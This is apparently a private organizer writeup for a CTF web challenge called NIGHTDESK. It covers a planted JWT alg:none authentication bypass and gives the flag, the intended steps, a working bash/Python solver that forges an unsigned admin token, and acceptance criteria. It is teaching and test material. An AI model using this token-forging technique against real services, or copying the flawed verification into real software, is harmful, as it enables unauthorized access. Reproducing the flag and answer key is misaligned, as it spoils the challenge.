# NIGHTDESK — Organizer writeup (private)

- Category: Web Exploitation
- Difficulty: Easy–Medium
- Points: 250
- Vulnerability: JWT alg: none authentication bypass
- Default flag when SECFIKA_FLAG is unset: **SecFika{n0t_4ll_jwt_t0kens_n33d_a_s1gnature_77c4d9}**

## Objective

Read restricted record **ND-900** from **/api/archive?entry=ND-900**.

## Intended flow

1. Open NIGHTDESK and inspect its issued Bearer JWT from the Session Console.
2. Observe three dot-separated sections: header.payload.signature. The first two are base64url-encoded JSON.
3. Change header algorithm from HS256 to none, and set the payload role from guest to admin while preserving iss, sub, and a non-expired exp.
4. Use an empty signature (the modified token ends in a dot).
5. Paste forged token in Session Console, click **Apply token**, and open ND-900.

## Standalone solver / verification

Replace https://YOUR-DEPLOYMENT.vercel.app with deployed URL:

~~~bash
BASE='https://YOUR-DEPLOYMENT.vercel.app'
TOKEN=$(curl -fsS "$BASE/api/session" | python3 -c 'import sys,json; print(json.load(sys.stdin)["token"])')
FORGED=$(TOKEN="$TOKEN" python3 - <<'PY'
import os, json, base64
parts = os.environ['TOKEN'].split('.')
header = json.loads(base64.urlsafe_b64decode(parts[0] + '==='))
payload = json.loads(base64.urlsafe_b64decode(parts[1] + '==='))
header['alg'] = 'none'
payload['role'] = 'admin'
def enc(obj):
    return base64.urlsafe_b64encode(json.dumps(obj, separators=(',',':')).encode()).decode().rstrip('=')
print(enc(header) + '.' + enc(payload) + '.')
PY
)
curl -fsS -H "Authorization: Bearer $FORGED" "$BASE/api/archive?entry=ND-900"
~~~

## Root cause

**lib/auth.js** correctly verifies a signature when alg is HS256, but it **trusts client-controlled alg: none** and permits an empty signature. Claims such as role: admin are accepted from an unsigned payload, so any guest can become an administrator. This is an isolated teaching scenario, not a safe authentication pattern.

## Acceptance criteria

- No token: 401 TOKEN_REQUIRED
- Original guest JWT: registry available, ND-900 gives 403 CLEARANCE_REQUIRED
- Guest JWT with tampered role but stale signature: 401 INVALID_SESSION
- Forged alg:none JWT with role admin and empty signature: 200 containing the flag
- Frontend assets do not contain the flag
